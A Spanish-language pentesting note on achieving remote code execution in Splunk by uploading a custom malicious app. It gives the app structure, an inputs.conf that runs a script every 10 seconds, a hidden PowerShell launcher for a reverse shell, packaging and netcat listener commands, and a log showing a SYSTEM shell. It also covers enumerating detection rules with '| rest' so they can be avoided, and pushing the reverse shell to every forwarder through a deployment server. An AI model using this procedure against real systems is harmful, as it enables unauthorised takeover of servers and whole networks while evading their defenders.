---
tags:
  - Web/Red-Team
  - Splunk
  - Pentesting/Explotacion
Descripción: "Con acceso admin (o a un Splunk Free), el RCE se consigue subiendo una aplicación Splunk custom que ejecuta un script (Python en Linux, PowerShell/Batch en Windows)"
Fecha de actualización: 2026-12-14
Nota previa: "[[00 - Descubrimiento y enumeración de Splunk]]"
Nota siguiente: "[[02 - Detección y evasión en Splunk]]"
Area: "[[Common Applications.base|Common Applications]]"
---

Con acceso admin (o a un [[00 - Descubrimiento y enumeración de Splunk|Splunk Free]]), el RCE se consigue <mark style="background: #FFB86CA6;">subiendo una **aplicación Splunk custom** que ejecuta un script</mark> (Python en Linux, PowerShell/Batch en Windows).

# SPL: lo que se puede hacer sin subir nada

Antes del RCE conviene saber que el propio lenguaje de búsqueda de Splunk (SPL) tiene comandos que tocan el sistema, y que con acceso de administrador no hace falta instalar ninguna aplicación:

| Comando SPL | Qué hace |
| - | - |
| `\| rest /services/...` | <mark style="background: #ADCCFFA6;">Consulta la API de gestión **desde la barra de búsqueda**</mark>, con la sesión actual |
| `\| inputlookup` / `\| outputlookup` | Lee y escribe ficheros CSV en el directorio de la aplicación |
| `\| script` | Ejecuta un script del directorio `bin/` de una aplicación |
| `\| collect` | Escribe resultados en un índice |
| `\| runshell` | Comando de depuración, no habilitado por defecto |

`| rest` es el más útil y el menos vigilado: <mark style="background: #FFB86CA6;">permite recorrer toda la API de gestión sin tocar el puerto 8089 ni autenticarse de nuevo</mark>, porque usa la sesión de la interfaz web. Con él se enumeran usuarios, roles, entradas de datos, aplicaciones instaladas y búsquedas guardadas.

```text
| rest /services/authentication/users | table title, roles, email
| rest /services/saved/searches | table title, search, cron_schedule
| rest /services/data/inputs/monitor | table title, index, sourcetype
| rest /services/apps/local | table title, version, disabled
```

> [!important]+
> La primera consulta tras obtener acceso debería ser `| rest /services/saved/searches`. <mark style="background: #8000E1A6;">Devuelve las reglas de detección de la organización con su consulta exacta y su programación</mark>, y eso informa cada decisión posterior: si hay una alerta por creación de procesos sospechosos, el vector de RCE de esta nota se va a ver; si no la hay, el hallazgo de que no la hay vale tanto como el RCE.
>
> `| outputlookup` merece una advertencia aparte: escribe ficheros dentro del directorio de una aplicación, lo que en combinación con `inputs.conf` es una vía de escritura previa al despliegue. No es RCE directo, pero sí escritura de fichero controlada con permisos de usuario de Splunk.

# La app maliciosa

Estructura mínima: `bin/` con el script y `default/inputs.conf` que le dice a Splunk que lo ejecute.

```text
splunk_shell/
├── bin/            → run.ps1 (reverse shell), run.bat (wrapper), rev.py (Linux)
└── default/
    └── inputs.conf
```

El `inputs.conf` activa el script y lo lanza cada 10 s:

```ini
[script://.\bin\run.bat]
disabled = 0
interval = 10
sourcetype = shell
```

El `run.bat` invoca el PowerShell one-liner en oculto:

```text
@ECHO OFF
PowerShell.exe -exec bypass -w hidden -Command "& '%~dpn0.ps1'"
Exit
```

Se empaqueta y se sube por **Settings → Install app from file**:

```shell-session
$ tar -cvzf updater.tar.gz splunk_shell/
$ sudo nc -lnvp 443        # listener; al subir la app se activa sola
...
connect to [10.10.14.15] from 10.129.201.50
PS C:\Windows\system32> whoami
nt authority\system
```

<mark style="background: #FF5582A6;">En Windows suele devolver `NT AUTHORITY\SYSTEM`</mark>; en Linux se usa `rev.py` (Python, siempre presente en Splunk) en vez del `.ps1`.

> [!important]+ Deployment server = compromiso masivo
> Si el Splunk comprometido es un **deployment server**, colocar la app en `$SPLUNK_HOME/etc/deployment-apps` <mark style="background: #8000E1A6;">empuja el reverse shell a **todos** los hosts con Universal Forwarder</mark> instalado. Un solo Splunk se convierte en RCE sobre decenas de máquinas — un pivote brutal en interno. (En entornos Windows, el forwarder no trae Python → usar PowerShell.)

> [!info]+ Herramientas
> [`reverse_shell_splunk`](https://github.com/0xjpuff/reverse_shell_splunk) automatiza la creación de la app. Recordar los vectores por CVE recientes de la [[00 - Descubrimiento y enumeración de Splunk|nota de discovery]] (CVE-2023-46214), aunque el abuso de app custom es el más fiable.

Lo que queda registrado de todo esto —y el hecho de que Splunk se registra a sí mismo—, en [[02 - Detección y evasión en Splunk]]; las herramientas, en [[03 - Arsenal de herramientas para Splunk]].

> [!info]+ Fuentes
> - [Splunk — Scripted inputs](https://docs.splunk.com/Documentation/Splunk/latest/AdvancedDev/ScriptSetup) y [`inputs.conf`](https://docs.splunk.com/Documentation/Splunk/latest/Admin/Inputsconf) (funcionalidad documentada: el `STDOUT` del script alimenta un índice) · [App packaging](https://docs.splunk.com/Documentation/Splunk/latest/AdvancedDev/PackageApp) · [`rest` command](https://docs.splunk.com/Documentation/SplunkCloud/latest/SearchReference/Rest) y [`outputlookup`](https://docs.splunk.com/Documentation/Splunk/latest/SearchReference/Outputlookup).
> - [Splunk — Deployment server](https://docs.splunk.com/Documentation/Splunk/latest/Updating/Aboutdeploymentserver) para `deployment-apps` y la distribución a los *forwarders*.
> - [`reverse_shell_splunk`](https://github.com/0xjpuff/reverse_shell_splunk).
> - Consultado 2026-12-14.
